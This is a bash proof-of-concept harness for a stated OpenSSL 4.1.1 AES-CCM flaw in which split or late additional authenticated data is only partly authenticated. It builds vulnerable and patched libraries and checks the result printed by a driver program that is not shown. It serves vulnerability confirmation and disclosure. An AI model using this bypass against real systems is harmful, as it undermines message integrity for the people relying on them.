#!/usr/bin/env bash
# CVE-2026-107495 (wildcard SslMimic) — OpenSSL 4.1.1 AES-CCM accepts a split
# AAD / second length / late AAD and authenticates only the last AAD chunk.
#
# Builds the unmodified OpenSSL 4.1.1 release libcrypto.a and the same tree
# with upstream fix e1f2d49c2caeab29ecfd2998f42e29479c46f979 applied, then runs
# the identical C driver against both libraries.
set -euo pipefail
cd "$(dirname "$0")"

ZIG_DIR="/home/millie/tools/toolchain/zig-linux-x86_64-0.14.0"
[ -x "$ZIG_DIR/zig" ] || { echo "zig not found at $ZIG_DIR/zig" >&2; exit 2; }
export PATH="$ZIG_DIR:$PATH"

mkdir -p build
SRC=build/openssl-4.1.1

if [ ! -f "$SRC/Makefile" ] || [ ! -f "$SRC/libcrypto.a" ]; then
  echo "[*] extracting and building OpenSSL 4.1.1 static libcrypto (zig cc)"
  rm -rf "$SRC"
  tar xzf vendor/openssl-4.1.1.tar.gz -C build
  (
    cd "$SRC"
    ./Configure linux-x86_64 no-docs no-tests no-shared \
      > "$OLDPWD/build/configure.log" 2>&1
    make -j2 build_libs > "$OLDPWD/build/make.log" 2>&1
  )
fi

if [ ! -f build/libcrypto-vuln.a ]; then
  echo "[*] caching unmodified OpenSSL 4.1.1 libcrypto.a"
  cp "$SRC/libcrypto.a" build/libcrypto-vuln.a
fi

if [ ! -f build/libcrypto-fixed.a ]; then
  echo "[*] applying upstream fix e1f2d49c2c and rebuilding libcrypto.a"
  if ! grep -q 'aad_set' "$SRC/providers/implementations/include/prov/ciphercommon_ccm.h"; then
    (cd "$SRC" && patch -p1 < "$OLDPWD/vendor/openssl-cve-2026-107495-fix.patch" \
      > "$OLDPWD/build/patch.log" 2>&1)
  fi
  (
    cd "$SRC"
    make -j2 build_libs > "$OLDPWD/build/make-fixed.log" 2>&1
  )
  cp "$SRC/libcrypto.a" build/libcrypto-fixed.a
fi

echo "[*] compiling driver against OpenSSL 4.1.1 (vulnerable) and patched fix"
zig cc -O1 -I "$SRC/include" -o build/driver_vuln driver.c build/libcrypto-vuln.a -lpthread -ldl -lm
zig cc -O1 -I "$SRC/include" -o build/driver_fixed driver.c build/libcrypto-fixed.a -lpthread -ldl -lm

echo
echo "=== unmodified OpenSSL 4.1.1 ==="
./build/driver_vuln | tee build/vuln.out
echo
echo "=== OpenSSL 4.1.1 + upstream fix e1f2d49c2c ==="
./build/driver_fixed | tee build/fixed.out

vuln_line=$(grep '^RESULT ' build/vuln.out | tail -1 || true)
fixed_line=$(grep '^RESULT ' build/fixed.out | tail -1 || true)

echo
echo "=== result ==="
echo "vulnerable: $vuln_line"
echo "fixed:      $fixed_line"

if echo "$vuln_line" | grep -q 'ref_ok=1 split_accepted=1 split_tag_differs=1 tamper_first_aad_accepted=1 tamper_second_aad_accepted=0' \
   && echo "$vuln_line" | grep -q 'len2_accepted=1 len2_tag_differs=1 .*late_aad_accepted=1 late_aad_tag_differs=1' \
   && echo "$fixed_line" | grep -q 'ref_ok=1 split_accepted=0 .*split_reject_reason=240 .*len2_accepted=0 .*len2_reject_reason=240 .*late_aad_accepted=0 .*late_aad_reject_reason=240'; then
  echo "[+] OpenSSL 4.1.1 accepted split AAD and produced a tag that omits the first 16-byte AAD chunk:"
  echo "    tampering with that chunk still decrypts and verifies, while the fixed build rejects"
  echo "    the second AAD/length/late-AAD calls with PROV_R_UPDATE_CALL_OUT_OF_ORDER (240)."
  echo "SSLMIMIC-CCM-PARTIAL-AAD-AUTH-CONFIRMED"
  exit 0
fi
echo "[!] vulnerability differential not demonstrated"
exit 1
